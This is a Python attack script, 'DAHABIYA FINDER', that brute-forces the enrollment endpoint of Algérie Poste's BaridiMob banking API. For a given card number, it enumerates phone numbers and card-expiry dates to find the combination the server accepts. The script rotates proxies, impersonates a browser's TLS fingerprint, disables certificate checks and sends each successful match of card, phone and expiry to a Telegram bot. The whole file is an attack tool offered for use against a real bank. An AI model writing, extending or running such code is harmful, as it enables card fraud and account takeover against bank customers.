import asyncio
import httpx
import json
import random
import time
import hashlib
import base64
import uuid
import sys
import os
import platform
from datetime import datetime
import urllib3

# Fix Windows FD limit for high concurrency
if platform.system() == 'Windows':
    asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())

# Suppress SSL warnings for cleaner terminal
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --- Configuration ---
import ssl

# SSL Context (Verified Cracker Config)
SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE

BASE_URL = "https://baridimob.poste.dz"
URL_DASHBOARD = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"

DEFAULT_HEADERS = {
    'Accept': 'application/json, application/*+json',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Spec-Revision': '29200428', 
    'Platform': 'android',
    'Accept-Language': 'fr-FR,en-US;q=0.9',
    'Host': 'baridimob.poste.dz',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'identity',
    'X-Requested-With': 'dz.poste.baridimob',
    'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)'
}

# Telegram Config - EDIT THESE
TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID_HERE"

def generate_stamp():
    import random, time, hashlib
    seed = f"{time.time()}{random.random()}{random.randint(0, 999999)}"
    return hashlib.sha512(seed.encode()).hexdigest()

def generate_mb_model(fields=None):
    if fields is None:
        fields = ['ext_phone', 'ext_cardNumber', 'ext_cardExpiryDate']
    import random, time, base64
    random_bytes = bytes([random.randint(0, 255) for _ in range(24)])
    token = base64.b64encode(random_bytes).decode('ascii')
    timestamp = int(time.time() * 1000)
    fields_str = '&'.join(fields)
    return f"{token}-{timestamp}-{fields_str}"

def send_telegram_notification(text):
    if TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN_HERE" or TELEGRAM_CHAT_ID == "YOUR_CHAT_ID_HERE":
        return
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        import requests as req
        req.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "Markdown"}, timeout=10)
    except: pass

import traceback
import requests

# --- Logging ---
LOG_DIR = "logs"
if not os.path.exists(LOG_DIR): os.makedirs(LOG_DIR)
SESSION_LOG = os.path.join(LOG_DIR, f"scan_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")

def log_to_file(text):
    with open(SESSION_LOG, "a", encoding="utf-8") as f:
        f.write(f"[{datetime.now().strftime('%H:%M:%S')}] {text}\n")

# --- Logic ---
class DahabiyaFinder:
    def __init__(self, card, phone_mask, proxy_file="proxies.txt"):
        self.card = card
        self.phone_mask = phone_mask
        self.proxies = self.load_proxies(proxy_file)
        self.found = False
        self.attempts = 0
        self.start_time = time.time()
        log_to_file(f"STARTING SESSION V1.15: Card={card[-4:]}, Mask={phone_mask}, Proxies={len(self.proxies)}")
        if '*' not in phone_mask:
            print("\n[!] WARNING: Single number check. (Tip: Use stars for search)")
        
    def load_proxies(self, path):
        if not os.path.exists(path):
            return []
        try:
            with open(path, "r") as f:
                return [line.strip() for line in f if line.strip() and not line.startswith("#")]
        except: return []

    def combination_generator(self):
        """Yields (phone, expiry) pairs - MM/YY, YYMM, MMYY"""
        if '*' not in self.phone_mask:
            phones = [self.phone_mask]
        else:
            parts = self.phone_mask.split('*')
            prefix = parts[0]
            suffix = parts[-1]
            stars_count = self.phone_mask.count('*')
            phones = (f"{prefix}{str(i).zfill(stars_count)}{suffix}" for i in range(10**stars_count))
        
        for phone in phones:
            for y in range(24, 31):
                for m in range(1, 13):
                    # Try all valid formats found in logs
                    yield phone, f"{m:02d}/{y}"
                    yield phone, f"{y}{m:02d}"
                    yield phone, f"{m:02d}{y}"

    async def check_session(self, phone, expiry_list, proxy=None):
        """V1.37: Apex Edition (curl_cffi impersonation)"""
        if self.found: return
        
        from curl_cffi.requests import AsyncSession
        
        # Match api.log profile loosely as chrome or specific android
        async with AsyncSession(impersonate="chrome110", verify=False) as session:
            if proxy:
                session.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
            
            try:
                # 1. Step: Fetch mb_model
                mb_model = None
                resp_init = await session.get(URL_DASHBOARD, headers=DEFAULT_HEADERS)
                if resp_init.status_code == 200:
                    data = resp_init.json()
                    for inp in data.get('step', {}).get('inputs', []):
                        if inp.get('id') == 'mb_model':
                            mb_model = inp.get('value')
                            break
                
                if not mb_model:
                    init_payload = {'language': 'en', 'locale': 'en', 'stamp': generate_stamp()}
                    resp_post = await session.post(URL_DASHBOARD, data=init_payload, headers=DEFAULT_HEADERS)
                    if resp_post.status_code == 200:
                        data = resp_post.json()
                        for inp in data.get('step', {}).get('inputs', []):
                            if inp.get('id') == 'mb_model':
                                mb_model = inp.get('value')
                                break
                
                if not mb_model:
                    mb_model = generate_mb_model(['ext_phone', 'ext_cardNumber', 'ext_cardExpiryDate'])

                # 2. Step: Verification Loop
                for expiry in expiry_list[:3]:
                    if self.found: break
                    self.attempts += 1
                    
                    payload = {
                        "language": "en", "locale": "en", "timeZone": "GMT+02:00",
                        "param.ext_phone": f"{phone[:4]} {phone[4:]}",
                        "param.ext_cardNumber": self.card,
                        "param.ext_cardExpiryDate": expiry,
                        "param.mb_model": mb_model,
                        "localeSource": "failed", "stamp": generate_stamp()
                    }
                    
                    resp = await session.post(URL_DASHBOARD, data=payload, headers=DEFAULT_HEADERS)
                    
                    if resp.status_code == 200:
                        data = resp.json()
                        res_code = data.get("result")
                        
                        if self.attempts % 5 == 0:
                            elapsed = time.time() - self.start_time
                            rps = self.attempts / elapsed if elapsed > 0 else 0
                            print(f"[*] Apex Scan: {phone}/{expiry} | RPS: {rps:.2f} | Res: {res_code}   ", end="\r", flush=True)

                        if res_code == 0:
                            self.found = True
                            msg = f"🎯 **DAHABIYA FOUND!**\nCard: `{self.card}`\nPhone: `{phone}`\nExpiry: `{expiry}`"
                            print(f"\n\n{msg}")
                            send_telegram_notification(msg)
                            log_to_file(f"SUCCESS: {phone} | {expiry}")
                            return
                        elif res_code == 1:
                            continue
                        elif res_code == 123:
                            break
            except: pass

    async def check_combination(self, phone, expiry_list, semaphore, proxy=None):
        if self.found: return
        async with semaphore:
            await self.check_session(phone, expiry_list, proxy)

    async def run(self, concurrency=8):
        print(f"[*] Starting DAHABIYA FINDER V1.22-MASTER")
        print(f"[*] Card: {self.card} | Mask: {self.phone_mask}")
        print(f"[*] Mode: Multi-Handshake (High Visibility)")
        
        semaphore = asyncio.Semaphore(concurrency)
        tasks = set()
        gen = self.combination_generator()
        
        # Buffer and group combinations
        buff = []
        try:
            while True:
                phone, expiry = next(gen)
                buff.append((phone, expiry))
                if len(buff) >= 50000: break # Safety cap
        except StopIteration: pass

        phone_groups = {}
        for phone, expiry in buff:
            if phone not in phone_groups: phone_groups[phone] = []
            phone_groups[phone].append(expiry)

        for phone, exp_list in phone_groups.items():
            if self.found: break
            for i in range(0, len(exp_list), 3):
                chunk = exp_list[i:i+3]
                proxy = random.choice(self.proxies) if self.proxies else None
                task = asyncio.create_task(self.check_combination(phone, chunk, semaphore, proxy))
                tasks.add(task)
                task.add_done_callback(tasks.discard)
                
                if len(tasks) >= concurrency:
                    await asyncio.sleep(0.05)
            
            await asyncio.sleep(0.01)
        
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)

        if not self.found:
            print("\n[!] Scan Complete. No valid combination found.")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python finder.py <card_number> <phone_mask>")
        sys.exit(1)
        
    card_num = sys.argv[1]
    mask = sys.argv[2]
    
    finder = DahabiyaFinder(card_num, mask)
    # 5 concurrent sessions is safe for most IPs/Proxies
    asyncio.run(finder.run(concurrency=5))
